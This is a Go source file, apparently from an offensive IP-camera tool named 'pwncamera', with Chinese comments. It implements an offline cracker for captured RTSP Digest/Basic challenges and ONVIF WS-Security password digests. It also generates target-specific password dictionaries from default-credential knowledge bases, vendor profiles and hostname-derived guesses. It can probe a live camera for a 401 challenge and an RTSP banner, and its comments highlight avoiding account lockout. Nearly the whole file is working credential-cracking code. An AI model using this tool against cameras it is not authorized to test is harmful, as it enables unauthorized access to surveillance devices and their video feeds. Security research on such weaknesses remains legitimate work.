// crack_engine.go 是 `crack` 的执行层：离线破解与目标字典生成。
//
// 为什么要把「破解」做成离线的：拿到一次 401 挑战或抓到的 WS-Security
// 头之后，哈希计算的全部输入（realm/nonce/created）都已经在手里，
// 本机按字典重放即可——不向设备发一个包，就不会触发账号锁定，也
// 允许把字典放大到在线爆破绝不敢跑的规模。
//
// 三条实现约束：
//   - 哈希逻辑必须复用协议层的同一份函数（DigestResponse /
//     WssePasswordDigest），两边各写一遍迟早会算出不同的结果；
//   - 字典来源必须可解释：知识库、厂商档案、目标推导三类分别计数，
//     命中时能说清「为什么这条候选会被排进来」；
//   - 所有面向用户的文案为中文，与其余子命令一致。
package functions

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"net"
	"os"
	"strings"
	"time"

	"github.com/ctkqiang/pwncamera/internal/model"
	"github.com/ctkqiang/pwncamera/internal/network/common"
	"github.com/ctkqiang/pwncamera/internal/network/onvif"
	"github.com/ctkqiang/pwncamera/internal/network/rtsp"
	"github.com/ctkqiang/pwncamera/internal/storage"
	"github.com/ctkqiang/pwncamera/internal/utilities"
)

// crack 支持的三种模式。
const (
	// crackModeDigest 离线破解 RTSP Digest / Basic 挑战。
	crackModeDigest = "digest"
	// crackModeWSSE 离线破解 ONVIF WS-Security PasswordDigest。
	crackModeWSSE = "wsse"
	// crackModeWordlist 生成目标相关字典。
	crackModeWordlist = "wordlist"
)

// crackModes 是合法模式集合。
var crackModes = map[string]bool{
	crackModeDigest:   true,
	crackModeWSSE:     true,
	crackModeWordlist: true,
}

// crackOptions 是 crack 子命令的完整参数集合。
// 各字段按模式取用：digest 用挑战与摘要，wsse 用 Nonce/Created/Digest，
// wordlist 用目标与厂商。空字段表示「该模式不需要」，不是「未填」。
type crackOptions struct {
	Mode string

	// —— digest 模式 ——
	Challenge     string // WWW-Authenticate 头原文
	Authorization string // 抓到的完整 Authorization 头（自动拆出 response/uri/nc/cnonce）
	URL           string // 从目标抓取 401 挑战
	Method        string // 参与哈希的请求方法
	URI           string // 参与哈希的请求 URI
	Response      string // 目标 response 摘要（十六进制或 Basic token）
	NC            string // qop=auth 的计数器
	CNonce        string // qop=auth 的客户端随机数
	Timeout       int    // 抓取挑战的超时（秒）

	// —— wsse 模式 ——
	Nonce    string // Base64(Nonce 原始字节)
	Created  string // WS-Security Created 时间戳
	Digest   string // Base64(SHA1(nonce||created||password))
	Username string // 已知用户名（仅用于展示，摘要与用户名无关）

	// —— 字典 ——
	Passwords string // 口令字典文件或字面值
	Usernames string // 用户名字典文件或字面值

	// —— wordlist 模式 ——
	Target string // 目标主机名，用于推导候选
	Banner string // RTSP Server 横幅，用于反推厂商
	Probe  bool   // 探测目标横幅以自动识别厂商
	Vendor string // 手工指定厂商
	Kind   string // 输出 passwords 还是 usernames
	Out    string // 输出文件（空表示打印到终端）
	Limit  int    // 最多输出条数（0 表示不限）
	JSON   bool
}

// runCrack 按模式分发。
func runCrack(ctx context.Context, options crackOptions) error {
	switch options.Mode {
	case crackModeDigest:
		return crackDigest(ctx, options)

	case crackModeWSSE:
		return crackWSSE(ctx, options)

	case crackModeWordlist:
		return crackWordlist(ctx, options)

	default:
		return fmt.Errorf("未知的 crack 模式: %s\n\n%s", options.Mode, crackUsage)
	}
}

//
// digest 模式
//

// crackDigest 离线破解一条 RTSP Digest / Basic 挑战。
func crackDigest(ctx context.Context, options crackOptions) error {
	scheme, params, targetResponse, uri, err := resolveDigestChallenge(ctx, options)
	if err != nil {
		return err
	}

	method := strings.ToUpper(strings.TrimSpace(options.Method))
	if method == "" {
		method = "DESCRIBE"
	}

	usernames := crackUsernamePool(ctx, options)
	passwords := crackPasswordPool(ctx, options)

	total := len(usernames) * len(passwords)
	if total == 0 {
		return errors.New("字典为空，请用 --passwords / --usernames 指定")
	}

	utilities.Heading("RTSP Digest 离线破解", method+" "+uri)
	utilities.Block([]utilities.KeyValue{
		{Key: "认证方案", Value: scheme},
		{Key: "realm", Value: displayOrDash(params["realm"])},
		{Key: "nonce", Value: displayOrDash(params["nonce"])},
		{Key: "URI", Value: uri},
		{Key: "目标摘要", Value: targetResponse},
		{Key: "字典规模", Value: fmt.Sprintf("%d 用户名 × %d 口令 = %d 次计算",
			len(usernames), len(passwords), total)},
	}, 2)

	utilities.Info("纯本地计算：不向目标发送任何数据包，不会触发账号锁定")

	utilities.StartProgress("离线计算...")
	utilities.SetProgressStart()

	completed := 0

	for _, username := range usernames {
		for _, password := range passwords {
			completed++

			candidate := crackDigestCandidate(scheme, username, password, method, uri, params)
			if candidate != "" && strings.EqualFold(candidate, targetResponse) {
				utilities.StopProgress()
				printCrackHit(scheme, username, password, uri)
				return nil
			}

			utilities.UpdateProgress(completed, total,
				fmt.Sprintf("计算 %s 的候选口令", displayOrDash(username)))
		}
	}

	utilities.StopProgress()

	return fmt.Errorf("字典未命中：共计算 %d 次，请换更大的字典（--passwords 指向文件）", completed)
}

// crackDigestCandidate 按方案算出候选摘要；方案不支持时返回空串。
func crackDigestCandidate(scheme string, username string, password string, method string, uri string, params map[string]string) string {
	switch scheme {
	case "digest":
		return rtsp.DigestResponse(username, password, method, uri, params)

	case "basic":
		return strings.TrimPrefix(rtsp.BasicAuthorization(username, password), "Basic ")

	default:
		return ""
	}
}

// resolveDigestChallenge 汇总三处输入：完整 Authorization 头、
// WWW-Authenticate 挑战、以及（可选）从目标实时抓取的挑战。
//
// 优先级刻意设计成「Authorization 提供答案侧、Challenge 提供问题侧」：
// 抓包时两头都会拿到，而 realm/nonce 只有挑战头是权威的。
func resolveDigestChallenge(ctx context.Context, options crackOptions) (string, map[string]string, string, string, error) {
	params := make(map[string]string)
	scheme := ""

	// 1. Authorization：response / uri / nc / cnonce 只在这里出现。
	if raw := strings.TrimSpace(options.Authorization); raw != "" {
		scheme, params = rtsp.ParseWWWAuthenticate(raw)
	}

	// 2. 挑战头：覆盖 realm/nonce/algorithm/qop 等「问题侧」字段。
	//    挑战里没有 response/uri/nc/cnonce，因此不会冲掉第 1 步的结果。
	if raw := strings.TrimSpace(options.Challenge); raw != "" {
		challengeScheme, challengeParams := rtsp.ParseWWWAuthenticate(raw)
		if scheme == "" {
			scheme = challengeScheme
		}

		for key, value := range challengeParams {
			params[key] = value
		}
	}

	// 3. 实时抓取：给 --url 时现场取一次 401 挑战，最接近真实交互。
	if strings.TrimSpace(options.URL) != "" {
		fetchedScheme, fetchedParams, err := fetchDigestChallenge(ctx, options.URL,
			common.PortTimeout(options.Timeout))
		if err != nil {
			return "", nil, "", "", err
		}

		if scheme == "" {
			scheme = fetchedScheme
		}

		for key, value := range fetchedParams {
			params[key] = value
		}
	}

	if scheme == "" {
		return "", nil, "", "", errors.New("缺少挑战：请给 --challenge、--authorization 或 --url")
	}

	// qop=auth 的摘要依赖 nc 与 cnonce，它们只存在于被发送过的
	// Authorization 头里；缺了就一定算不出来，宁可报错也不静默全错。
	if scheme == "digest" && strings.TrimSpace(params["qop"]) != "" {
		if params["nc"] == "" {
			params["nc"] = strings.TrimSpace(options.NC)
		}
		if params["cnonce"] == "" {
			params["cnonce"] = strings.TrimSpace(options.CNonce)
		}

		if params["nc"] == "" || params["cnonce"] == "" {
			return "", nil, "", "", errors.New(
				"该挑战使用 qop=auth，摘要依赖 nc 与 cnonce；请用 --authorization 提供抓到的完整认证头，或显式给 --nc 与 --cnonce")
		}
	}

	targetResponse := strings.TrimSpace(options.Response)
	if targetResponse == "" {
		targetResponse = strings.TrimPrefix(strings.TrimSpace(params["response"]), `"`)
	}

	if targetResponse == "" {
		return "", nil, "", "", errors.New("缺少目标摘要：请给 --response（或 --authorization 里的 response）")
	}
	targetResponse = strings.TrimPrefix(targetResponse, "Basic ")
	targetResponse = strings.Trim(targetResponse, `"`)

	uri := strings.TrimSpace(options.URI)
	if uri == "" {
		uri = strings.Trim(params["uri"], `"`)
	}
	if uri == "" && strings.TrimSpace(options.URL) != "" {
		uri = rtsp.ParseURL(options.URL).Path
	}
	if uri == "" {
		uri = "/"
	}

	if scheme == "digest" {
		if params["realm"] == "" || params["nonce"] == "" {
			return "", nil, "", "", errors.New("挑战缺少 realm 或 nonce，无法计算 Digest 摘要")
		}
	}

	return scheme, params, targetResponse, uri, nil
}

// fetchDigestChallenge 向目标发一条不带凭据的 DESCRIBE，取回 401 挑战。
func fetchDigestChallenge(ctx context.Context, rawURL string, timeout time.Duration) (string, map[string]string, error) {
	parts := rtsp.ParseURL(rawURL)
	if parts.Host == "" {
		return "", nil, errors.New("--url 缺少主机")
	}

	response, err := rtsp.Send(ctx, parts.Host, parts.Port, "DESCRIBE", rawURL, timeout,
		map[string]string{"Accept": "application/sdp"})
	if err != nil {
		return "", nil, fmt.Errorf("获取挑战失败: %w", err)
	}

	if response.StatusCode != 401 {
		return "", nil, fmt.Errorf("目标返回 %d 而不是 401，没有可破解的挑战", response.StatusCode)
	}

	header := response.Headers["www-authenticate"]
	if header == "" {
		return "", nil, errors.New("401 应答缺少 WWW-Authenticate 头")
	}

	scheme, params := rtsp.ParseWWWAuthenticate(header)
	return scheme, params, nil
}

//
// wsse 模式
//

// crackWSSE 离线破解 ONVIF WS-Security UsernameToken 的 PasswordDigest。
//
// 摘要 = Base64(SHA1(nonce_raw || created || password))，与用户名无关，
// 因此只需要遍历口令字典；用户名仅用于展示与后续利用。
func crackWSSE(ctx context.Context, options crackOptions) error {
	nonceText := strings.TrimSpace(options.Nonce)
	if nonceText == "" {
		return errors.New("wsse 模式需要 --nonce（抓到的 Base64 Nonce）")
	}

	created := strings.TrimSpace(options.Created)
	if created == "" {
		return errors.New("wsse 模式需要 --created（WS-Security Created 时间戳）")
	}

	digestText := strings.TrimSpace(options.Digest)
	if digestText == "" {
		return errors.New("wsse 模式需要 --digest（抓到的 Base64 PasswordDigest）")
	}

	nonceRaw, err := decodeBase64Loose(nonceText)
	if err != nil {
		return fmt.Errorf("Nonce 不是合法的 Base64: %w", err)
	}

	// 目标摘要按「解码后的字节」比较：抓包与手工粘贴的 Base64 常有
	// 换行 / 无填充差异，先归一化再比，避免格式差异掩盖正确口令。
	expectedRaw, expectedDecodeErr := decodeBase64Loose(digestText)

	passwords := crackPasswordPool(ctx, options)
	if len(passwords) == 0 {
		return errors.New("字典为空，请用 --passwords 指定")
	}

	utilities.Heading("ONVIF WS-Security 离线破解", displayOrDash(options.Username))
	utilities.Block([]utilities.KeyValue{
		{Key: "Nonce 字节", Value: fmt.Sprintf("%d 字节", len(nonceRaw))},
		{Key: "Created", Value: created},
		{Key: "目标摘要", Value: displayOrDash(options.Digest)},
		{Key: "字典规模", Value: fmt.Sprintf("%d 条口令", len(passwords))},
	}, 2)

	utilities.Info("纯本地计算：不向目标发送任何数据包；摘要与用户名无关，只遍历口令")

	utilities.StartProgress("离线计算...")
	utilities.SetProgressStart()

	for index, password := range passwords {
		// 候选是 Base64 字符串，先解码成字节再与目标比；
		// 目标解不出 Base64 时退回原文字符串比较（覆盖手工粘贴裸摘要）。
		candidate := onvif.WssePasswordDigest(nonceRaw, created, password)

		hit := false
		if expectedDecodeErr == nil {
			if candidateRaw, decodeError := decodeBase64Loose(candidate); decodeError == nil {
				hit = bytes.Equal(candidateRaw, expectedRaw)
			}
		} else {
			hit = candidate == digestText
		}

		if hit {
			utilities.StopProgress()
			printCrackHit("wsse", options.Username, password, "")
			return nil
		}

		utilities.UpdateProgress(index+1, len(passwords), "计算候选口令")
	}

	utilities.StopProgress()

	return fmt.Errorf("字典未命中：共计算 %d 次，请换更大的字典（--passwords 指向文件）", len(passwords))
}

//
// wordlist 模式
//

// crackWordlist 生成目标相关字典。
func crackWordlist(ctx context.Context, options crackOptions) error {
	usernames, passwords, notes, err := buildCrackWordlist(ctx, options)
	if err != nil {
		return err
	}

	kind := strings.ToLower(strings.TrimSpace(options.Kind))
	if kind == "" {
		kind = "passwords"
	}

	var items []string
	switch kind {
	case "passwords":
		items = passwords
	case "usernames":
		items = usernames
	default:
		return fmt.Errorf("--kind 只能是 passwords 或 usernames，收到 %q", kind)
	}

	if options.Limit > 0 && len(items) > options.Limit {
		utilities.Info("字典 %d 条，按 --limit 截断为 %d 条", len(items), options.Limit)
		items = items[:options.Limit]
	}

	if options.JSON {
		payload := struct {
			Kind    string   `json:"kind"`
			Count   int      `json:"count"`
			Sources []string `json:"sources"`
			Items   []string `json:"items"`
		}{
			Kind:    kind,
			Count:   len(items),
			Sources: notes,
			Items:   items,
		}

		encoded, marshalError := json.MarshalIndent(payload, "", "  ")
		if marshalError != nil {
			return marshalError
		}

		utilities.Println(string(encoded))
		return nil
	}

	utilities.Heading("目标字典", fmt.Sprintf("%s（%d 条）", kind, len(items)))

	for _, note := range notes {
		utilities.Info2("%s", note)
	}

	if options.Out != "" {
		// 字典可能含真实口令，按仅属主可读落盘。
		if writeError := os.WriteFile(options.Out, []byte(strings.Join(items, "\n")+"\n"), 0o600); writeError != nil {
			return fmt.Errorf("写入字典失败: %w", writeError)
		}

		utilities.Success("已写入 %s（%d 条）", options.Out, len(items))
		return nil
	}

	for _, item := range items {
		utilities.Println(item)
	}

	return nil
}

// buildCrackWordlist 汇总三类来源：知识库、厂商档案、目标推导。
// 返回值附带来源说明，便于在输出里解释「候选从哪来」。
func buildCrackWordlist(ctx context.Context, options crackOptions) ([]string, []string, []string, error) {
	notes := make([]string, 0, 6)
	usernames := make([]string, 0, 128)
	passwords := make([]string, 0, 128)

	onvifKnowledge, onvifError := storage.LoadOnvifKnowledgeBase()
	if onvifError != nil {
		notes = append(notes, "ONVIF 知识库不可用："+onvifError.Error())
	}

	rtspKnowledge, rtspError := storage.LoadRtspKnowledgeBase()
	if rtspError != nil {
		notes = append(notes, "RTSP 知识库不可用："+rtspError.Error())
	}

	vendor := resolveCrackVendor(ctx, options, rtspKnowledge)

	if onvifError == nil {
		usernames = append(usernames, onvifKnowledge.Usernames...)
		passwords = append(passwords, onvifKnowledge.Passwords...)
		notes = append(notes, fmt.Sprintf("ONVIF 知识库：%d 用户名 / %d 口令",
			len(onvifKnowledge.Usernames), len(onvifKnowledge.Passwords)))
	}

	if rtspError == nil {
		usernames = append(usernames, rtspKnowledge.CommonCreds.Usernames...)
		passwords = append(passwords, rtspKnowledge.CommonCreds.Passwords...)
		notes = append(notes, fmt.Sprintf("RTSP 通用凭据：%d 用户名 / %d 口令",
			len(rtspKnowledge.CommonCreds.Usernames), len(rtspKnowledge.CommonCreds.Passwords)))
	}

	if vendor != "" && rtspError == nil {
		if entry := storage.FindVendorEntry(vendor, rtspKnowledge); entry != nil {
			usernames = append(usernames, entry.Creds.Usernames...)
			passwords = append(passwords, entry.Creds.Passwords...)
			notes = append(notes, fmt.Sprintf("厂商档案 %s：%d 用户名 / %d 口令",
				entry.Name, len(entry.Creds.Usernames), len(entry.Creds.Passwords)))
		} else {
			notes = append(notes, fmt.Sprintf("厂商 %q 不在知识库中，已跳过厂商档案", vendor))
		}
	}

	derived := deriveTargetSecrets(options.Target, vendor)
	if len(derived) > 0 {
		usernames = append(usernames, derived...)
		passwords = append(passwords, derived...)
		notes = append(notes, fmt.Sprintf("目标推导：%d 条（主机名标签 / 厂商变体）", len(derived)))
	}

	return uniqueStrings(usernames), uniqueStrings(passwords), notes, nil
}

// resolveCrackVendor 依次从「手工指定 → 横幅文本 → 现场探测」识别厂商。
func resolveCrackVendor(ctx context.Context, options crackOptions, knowledge model.RtspKnowledgeBase) string {
	if vendor := strings.TrimSpace(options.Vendor); vendor != "" {
		return vendor
	}

	if banner := strings.TrimSpace(options.Banner); banner != "" {
		if vendor := storage.IdentifyVendorFromBanner(banner, knowledge); vendor != "" {
			utilities.Info("由横幅识别出厂商: %s", vendor)
			return vendor
		}

		utilities.Warn("横幅 %q 未匹配到已知厂商", banner)
		return ""
	}

	if !options.Probe || strings.TrimSpace(options.Target) == "" || len(knowledge.Ports) == 0 {
		return ""
	}

	utilities.Info("探测目标 RTSP 横幅以识别厂商...")

	ports := ResolveRtspPorts(ctx, options.Target, knowledge, 0, nil,
		common.PortTimeout(constantsCrackPortTimeout))

	for _, port := range ports {
		banner, err := rtsp.DetectBanner(ctx, options.Target, port, common.PortTimeout(constantsCrackPortTimeout))
		if err != nil || banner == "" {
			continue
		}

		utilities.Info("端口 %d 的 RTSP 横幅: %s", port, banner)

		if vendor := storage.IdentifyVendorFromBanner(banner, knowledge); vendor != "" {
			utilities.Success("由横幅识别出 RTSP 厂商: %s", vendor)
			return vendor
		}
	}

	return ""
}

// constantsCrackPortTimeout 是横幅探测的单端口超时（秒）。
const constantsCrackPortTimeout = 3

// deriveTargetSecrets 从目标主机名与厂商推导候选口令。
//
// 现场规律：设备的主机名段、厂商名常常就是口令本身（cam-301 → cam301、
// Hikvision → hikvision123）。只做确定性的变形，不引入随机或年份猜测，
// 保证同一目标每次生成的字典完全一致，便于 diff 与复现。
func deriveTargetSecrets(target string, vendor string) []string {
	normalized := common.NormalizeHost(target)
	if strings.TrimSpace(normalized) == "" && strings.TrimSpace(vendor) == "" {
		return nil
	}

	seen := make(map[string]bool, 32)
	derived := make([]string, 0, 32)

	add := func(value string) {
		trimmed := strings.TrimSpace(value)
		if trimmed == "" {
			return
		}

		key := strings.ToLower(trimmed)
		if seen[key] {
			return
		}

		seen[key] = true
		derived = append(derived, trimmed)
	}

	// 主机名：完整值 + 各段标签。IP 字面量没有推导价值，跳过。
	if normalized != "" && net.ParseIP(normalized) == nil {
		add(normalized)
		add(strings.ToLower(normalized))

		for _, label := range strings.FieldsFunc(normalized, func(r rune) bool {
			return r == '.' || r == '-' || r == '_' || r == ':'
		}) {
			add(label)
			add(strings.ToLower(label))
		}
	}

	if vendor != "" {
		lower := strings.ToLower(vendor)

		add(vendor)
		add(lower)
		add(strings.ToUpper(vendor))

		// 出厂改密时最常见的几种后缀变形。
		for _, suffix := range []string{"123", "888", "666", "@123", "2024", "2025"} {
			add(lower + suffix)
		}
	}

	return derived
}

//
// 字典与工具函数
//

// crackPasswordPool 返回口令候选：显式字典优先，否则用知识库 + 目标推导。
func crackPasswordPool(ctx context.Context, options crackOptions) []string {
	if strings.TrimSpace(options.Passwords) != "" {
		return uniqueStrings(ResolveCredentialValues(options.Passwords))
	}

	_, passwords, _, err := buildCrackWordlist(ctx, options)
	if err != nil {
		return nil
	}

	return passwords
}

// crackUsernamePool 返回用户名候选：显式字典优先，否则用知识库 + 目标推导。
func crackUsernamePool(ctx context.Context, options crackOptions) []string {
	if strings.TrimSpace(options.Usernames) != "" {
		return uniqueStrings(ResolveCredentialValues(options.Usernames))
	}

	usernames, _, _, err := buildCrackWordlist(ctx, options)
	if err != nil {
		return nil
	}

	return usernames
}

// printCrackHit 输出命中结果。Basic / digest 给出完整可用组合，
// wsse 额外提示「摘要与用户名无关」。
func printCrackHit(scheme string, username string, password string, uri string) {
	utilities.Success("命中口令: %s", displayOrDash(password))

	pairs := []utilities.KeyValue{
		{Key: "用户名", Value: displayOrDash(username)},
		{Key: "口令", Value: password},
		{Key: "方案", Value: scheme},
	}

	if uri != "" {
		pairs = append(pairs, utilities.KeyValue{Key: "URI", Value: uri})
	}

	if scheme == "wsse" {
		pairs = append(pairs, utilities.KeyValue{Key: "提示", Value: "WS-Security 摘要与用户名无关，可直接用于 ONVIF 认证"})
	}

	utilities.Block(pairs, 3)
}

// displayOrDash 把空值显示成「-」，避免输出里出现大片空白。
func displayOrDash(value string) string {
	trimmed := strings.TrimSpace(value)
	if trimmed == "" {
		return "-"
	}

	return trimmed
}

// decodeBase64Loose 依次尝试标准 / 无填充 / URL 变体的 Base64 解码。
// 抓包与手工粘贴常把换行和填充弄丢，严格解码会把合法输入判成非法。
func decodeBase64Loose(value string) ([]byte, error) {
	compact := strings.Map(func(r rune) rune {
		if r == '\r' || r == '\n' || r == ' ' || r == '\t' {
			return -1
		}
		return r
	}, value)

	for _, encoding := range []*base64.Encoding{
		base64.StdEncoding,
		base64.RawStdEncoding,
		base64.URLEncoding,
		base64.RawURLEncoding,
	} {
		if decoded, err := encoding.DecodeString(compact); err == nil {
			return decoded, nil
		}
	}

	return nil, errors.New("无法解码为 Base64")
}
